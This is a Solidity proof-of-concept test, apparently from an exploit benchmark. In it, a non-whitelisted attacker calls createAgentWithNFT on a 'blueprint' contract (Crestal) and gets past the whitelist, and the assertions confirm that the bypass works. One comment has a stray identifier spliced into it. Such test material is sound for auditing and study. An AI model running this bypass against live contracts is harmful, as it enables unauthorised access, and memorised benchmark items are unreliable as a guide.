// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        uint256 tokenId = 4242;
        bytes32 pid = bytes32(uint256(0x123456789));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);

        // Owner configures the NFT contract used_576_L07_r1 by the unrestricted NFT path.
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not set");
    }
}
